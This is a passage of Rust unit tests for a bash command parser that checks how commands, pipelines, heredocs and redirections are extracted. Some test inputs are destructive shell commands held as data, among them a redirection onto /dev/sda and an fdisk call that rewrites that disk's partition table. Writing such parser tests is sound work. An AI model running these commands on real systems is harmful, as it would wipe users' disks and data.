        assert_eq!(artifact.status, ParseStatus::Complete);
        assert!(artifact.commands.is_empty());
        assert_eq!(artifact.redirections.len(), 1);

        let redirection = &artifact.redirections[0];
        assert_eq!(redirection.kind, RedirectionKind::File);
        assert_eq!(redirection.operator.as_deref(), Some(">"));
        let target = redirection
            .target
            .as_ref()
            .expect("expected file redirection target");
        assert_eq!(target.text, "/dev/sda");
        assert_eq!(redirection.parent_command_name, None);
        assert_eq!(redirection.parent_command_span, None);
    }

    #[test]
    fn parse_command_extracts_herestring_redirection() {
        let artifact = parse_command(r#"bash <<< "echo ok""#, ShellKind::Bash)
            .expect("expected parse to succeed");

        assert_eq!(artifact.redirections.len(), 1);

        let redirection = &artifact.redirections[0];
        assert_eq!(redirection.kind, RedirectionKind::HereString);
        assert_eq!(redirection.operator.as_deref(), Some("<<<"));
        let content = redirection
            .content
            .as_ref()
            .expect("expected herestring content");
        assert_eq!(content.text, "echo ok");
        assert!(content.quoted);
        assert_eq!(redirection.parent_command_name.as_deref(), Some("bash"));
        assert_eq!(
            redirection.parent_command_span,
            Some(artifact.commands[0].span.clone())
        );
    }

    #[test]
    fn parse_command_extracts_ansi_c_herestring_redirection() {
        let artifact = parse_command(r#"fdisk /dev/sda <<<$'g\nw\n'"#, ShellKind::Bash)
            .expect("expected parse to succeed");

        assert_eq!(artifact.redirections.len(), 1);

        let redirection = &artifact.redirections[0];
        assert_eq!(redirection.kind, RedirectionKind::HereString);
        let content = redirection
            .content
            .as_ref()
            .expect("expected herestring content");
        assert_eq!(content.text, "g\nw\n");
        assert!(content.quoted);
        assert_eq!(content.node_kind, "ansi_c_string");
    }

    #[test]
    fn heredoc_after_logical_list_keeps_its_real_command_boundary() {
        let raw = "cd /tmp && cat <<'EOF'\nhello\nEOF";
        let artifact = parse_command(raw, ShellKind::Bash).unwrap();
        assert_eq!(
            artifact.status,
            ParseStatus::Complete,
            "{:?}",
            artifact.diagnostics
        );
        assert_eq!(
            artifact
                .commands
                .iter()
                .filter_map(|c| c.command_name.as_deref())
                .collect::<Vec<_>>(),
            ["cd", "cat"]
        );
    }

    #[test]
    fn lone_stdin_dash_before_conditional_heredoc_is_original_argv() {
        let raw = "true && python - <<'EOF'\nprint(1)\nEOF";
        let artifact = parse_command(raw, ShellKind::Bash).unwrap();
        assert_eq!(
            artifact.status,
            ParseStatus::Complete,
            "{:?}",
            artifact.diagnostics
        );
        assert_eq!(artifact.commands[1].tokens[0].text, "-");
        let token = &artifact.commands[1].tokens[0];
        assert_eq!(&raw[token.span.start_byte..token.span.end_byte], "-");
    }

    #[test]
    fn piped_heredoc_stdin_dash_keeps_pipeline_and_descriptor_ownership() {
        let raw = "python - <<'EOF' 2>&1 | head -20\nprint(1)\nEOF";
        let artifact = parse_command(raw, ShellKind::Bash).unwrap();
        assert_eq!(
            artifact.status,
            ParseStatus::Complete,
            "{:?}",
            artifact.diagnostics
        );
        assert_eq!(
            artifact
                .commands
                .iter()
                .filter_map(|c| c.command_name.as_deref())
                .collect::<Vec<_>>(),
            ["python", "head"]
        );
        assert_eq!(artifact.commands[0].tokens[0].text, "-");
        assert!(artifact.commands.iter().all(|c| c.in_pipeline));
        assert!(
            artifact
                .commands
                .iter()
                .all(|c| c.top_level_span.end_byte == raw.len())
        );
    }

    #[test]
    fn parse_command_extracts_heredoc_redirection() {
        let artifact = parse_command("bash <<'EOF'\necho ok\nEOF", ShellKind::Bash)
            .expect("expected parse to succeed");

        assert_eq!(artifact.redirections.len(), 1);

        let redirection = &artifact.redirections[0];
        assert_eq!(redirection.kind, RedirectionKind::HereDoc);
        assert_eq!(redirection.operator.as_deref(), Some("<<"));
        let content = redirection
            .content
            .as_ref()
            .expect("expected heredoc content");
        assert_eq!(content.text, "echo ok\n");
        assert!(!content.quoted);
        assert_eq!(content.node_kind, "heredoc_body");
        assert_eq!(redirection.parent_command_name.as_deref(), Some("bash"));
        assert_eq!(
            redirection.parent_command_span,
            Some(artifact.commands[0].span.clone())
        );
    }

    #[test]
    fn parse_command_groups_commands_by_pipeline_span() {
        let artifact = parse_command("cat a | bash; echo ok | sh", ShellKind::Bash)
            .expect("expected parse to succeed");

        assert_eq!(artifact.commands.len(), 4);
        assert!(artifact.commands.iter().all(|command| command.in_pipeline));

        let first_pipeline = artifact.commands[0]
            .pipeline_span
            .as_ref()
            .expect("expected first command to have pipeline span");
        let second_pipeline = artifact.commands[2]
            .pipeline_span
            .as_ref()
            .expect("expected third command to have pipeline span");

        assert_eq!(
            artifact.commands[1].pipeline_span.as_ref(),
            Some(first_pipeline)
        );
        assert_eq!(
            artifact.commands[3].pipeline_span.as_ref(),
            Some(second_pipeline)
        );
        assert_ne!(first_pipeline, second_pipeline);
    }

    #[test]
    fn parse_command_uses_one_execution_pipeline_with_a_redirected_middle_stage() {
        let artifact = parse_command(
            r#"find . -name "*.md" -o -name "*.txt" | xargs grep -l "site:\|inurl:\|intitle:\|filetype:" 2>/dev/null | head -10"#,
            ShellKind::Bash,
        )
        .expect("expected parse to succeed");

        assert_eq!(artifact.commands.len(), 3);
        assert!(artifact.commands.iter().all(|command| command.in_pipeline));
        assert!(
            artifact
                .commands
                .iter()
                .all(|command| command.pipeline_span.is_some())
        );
        assert_eq!(
            artifact.commands[0].pipeline_span.as_ref(),
            artifact.commands[1].pipeline_span.as_ref()
        );
        assert_eq!(
            artifact.commands[1].pipeline_span.as_ref(),
            artifact.commands[2].pipeline_span.as_ref()
        );
        assert_eq!(
            artifact.commands[0].pipeline_position,
            Some(PipelinePosition::First)
        );
        assert_eq!(
            artifact.commands[1].pipeline_position,
            Some(PipelinePosition::Middle)
        );
        assert_eq!(
            artifact.commands[2].pipeline_position,
            Some(PipelinePosition::Last)
        );
        assert_eq!(
            artifact.redirections[0].parent_command_span.as_ref(),
            Some(&artifact.commands[1].span)
        );
        assert!(artifact.redirections[0].opening_statement.is_none());
        assert_eq!(
            artifact.commands[0].top_level_span,
            artifact.commands[2].top_level_span
        );
    }

    #[test]
    fn parse_command_preserves_redirection_target_operand_metadata() {
        let artifact = parse_command(r#"echo hi > "$OUT""#, ShellKind::Bash)
            .expect("expected parse to succeed");

        let target = artifact.redirections[0]
            .target
            .as_ref()
            .expect("expected file redirection target");

        assert_eq!(target.text, "$OUT");
        assert!(target.quoted);
        assert_eq!(target.node_kind, "string");
    }

    #[test]
    fn parse_command_marks_partial_when_tree_contains_error_nodes() {
        let artifact = parse_command(r#"echo "unterminated"#, ShellKind::Bash)
            .expect("expected parse to return partial artifact");

        assert_eq!(artifact.status, ParseStatus::Partial);
        assert!(!artifact.diagnostics.is_empty());
    }

    #[test]
    fn parse_command_rejects_unsupported_shell_kinds() {
        let error = parse_command("Write-Host hello", ShellKind::Powershell)
            .expect_err("expected unsupported shell error");

        assert_eq!(error, ParseError::UnsupportedShell(ShellKind::Powershell));
    }
}
